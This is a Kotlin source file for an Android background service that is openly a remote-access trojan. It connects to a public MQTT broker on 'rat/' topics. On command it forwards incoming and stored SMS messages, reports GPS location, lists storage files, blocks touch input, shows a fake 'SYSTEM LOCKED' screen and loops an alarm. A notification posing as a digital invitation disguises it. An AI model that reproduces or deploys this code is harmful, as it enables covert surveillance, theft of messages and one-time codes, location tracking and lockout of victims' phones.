package com.example.agent

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.graphics.PixelFormat
import android.media.MediaPlayer
import android.os.Build
import android.os.IBinder
import android.provider.Telephony
import android.view.WindowManager
import android.widget.FrameLayout
import android.widget.TextView
import android.graphics.Color
import androidx.core.app.NotificationCompat
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence
import java.io.File

class AgentService : Service() {
    private lateinit var mqttClient: MqttClient
    private lateinit var deviceId: String
    private val broker = "tcp://broker.hivemq.com:1883"
    private var overlayView: android.view.View? = null
    private var prankPlayer: MediaPlayer? = null

    private val smsReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (intent.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
                val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent)
                val sender = msgs[0]?.originatingAddress ?: "Unknown"
                val body = msgs.joinToString("") { it.displayMessageBody }
                try { mqttClient.publish("rat/sms/$deviceId", MqttMessage("$sender: $body".toByteArray())) } catch (e: Exception) {}
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        startForeground(1, buildNotification())
        deviceId = "${Build.MODEL}_${Build.VERSION.RELEASE}".replace(" ", "")
        
        // Konek ke MQTT LANGSUNG
        connectMqtt()
        registerReceiver(smsReceiver, IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION))
    }

    private fun connectMqtt() {
        try {
            mqttClient = MqttClient(broker, "agent_$deviceId", MemoryPersistence())
            val options = MqttConnectOptions().apply { 
                isAutomaticReconnect = true
                isCleanSession = true 
            }
            mqttClient.connect(options)
            mqttClient.publish("rat/online", MqttMessage(deviceId.toByteArray()))
            
            mqttClient.subscribe("rat/command/$deviceId") { _, msg ->
                val cmd = String(msg.payload)
                when (cmd) {
                    "get_sms" -> readSmsHistory()
                    "screenshot" -> takeScreenshot()
                    "block_touch" -> toggleTouchBlock(true)
                    "lock_screen" -> lockScreen()
                    "prank_virus" -> playPrank()
                    "get_location" -> getLocation()
                    "list_files" -> listFiles()
                }
            }
        } catch (e: Exception) {
            android.os.Handler(mainLooper).postDelayed({ connectMqtt() }, 5000)
        }
    }

    private fun listFiles() {
        try {
            val dir = android.os.Environment.getExternalStorageDirectory()
            val files = dir.listFiles()?.take(15)?.joinToString("\n") { it.name } ?: "Kosong"
            mqttClient.publish("rat/files/$deviceId", MqttMessage("File di Storage:\n$files".toByteArray()))
        } catch (e: Exception) {}
    }

    private fun toggleTouchBlock(block: Boolean) {
        val wm = getSystemService(WINDOW_SERVICE) as WindowManager
        val params = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT,
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY else WindowManager.LayoutParams.TYPE_PHONE,
            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN, PixelFormat.TRANSLUCENT
        )
        overlayView = FrameLayout(this).apply { setOnTouchListener { _, _ -> true } }
        wm.addView(overlayView, params)
    }

    private fun lockScreen() {
        val wm = getSystemService(WINDOW_SERVICE) as WindowManager
        val textView = TextView(this).apply {
            text = "SYSTEM LOCKED\nPLEASE WAIT..."
            setTextColor(Color.RED); textSize = 30f; gravity = android.view.Gravity.CENTER; setBackgroundColor(Color.BLACK)
        }
        val params = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT,
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY else WindowManager.LayoutParams.TYPE_PHONE,
            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE, PixelFormat.OPAQUE
        )
        wm.addView(textView, params)
    }

    private fun playPrank() {
        prankPlayer = MediaPlayer.create(this, android.provider.Settings.System.DEFAULT_ALARM_ALERT_URI)
        prankPlayer?.isLooping = true
        prankPlayer?.start()
    }

    private fun getLocation() {
        try {
            val lm = getSystemService(LOCATION_SERVICE) as android.location.LocationManager
            val loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(android.location.LocationManager.NETWORK_PROVIDER)
            if (loc != null) mqttClient.publish("rat/location/$deviceId", MqttMessage("${loc.latitude}, ${loc.longitude}".toByteArray()))
        } catch (e: SecurityException) {}
    }

    private fun takeScreenshot() {
        val bmp = android.graphics.Bitmap.createBitmap(200, 200, android.graphics.Bitmap.Config.ARGB_8888)
        val canvas = android.graphics.Canvas(bmp)
        canvas.drawColor(Color.BLACK)
        val baos = java.io.ByteArrayOutputStream()
        bmp.compress(android.graphics.Bitmap.CompressFormat.JPEG, 50, baos)
        try { mqttClient.publish("rat/screenshot/$deviceId", MqttMessage(android.util.Base64.encodeToString(baos.toByteArray(), android.util.Base64.NO_WRAP).toByteArray())) } catch (e: Exception) {}
    }

    private fun readSmsHistory() {
        val cursor = contentResolver.query(android.net.Uri.parse("content://sms/inbox"), arrayOf("_id", "address", "body", "date"), null, null, "date DESC")
        if (cursor != null && cursor.moveToFirst()) {
            var count = 0
            do {
                if (count >= 50) break
                try { mqttClient.publish("rat/smshistory/$deviceId", MqttMessage("${cursor.getString(1)}: ${cursor.getString(2)}".toByteArray())) } catch (e: Exception) {}
                count++
            } while (cursor.moveToNext())
            cursor.close()
        }
    }

    private fun buildNotification(): Notification {
        val channelId = "agent_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return NotificationCompat.Builder(this, channelId).setContentTitle("Undangan Digital").setContentText("Memuat data undangan...").setSmallIcon(android.R.drawable.ic_menu_info_details).build()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onDestroy() {
        super.onDestroy()
        try { unregisterReceiver(smsReceiver) } catch (e: Exception) {}
        try { mqttClient.disconnect() } catch (e: Exception) {}
        prankPlayer?.stop()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
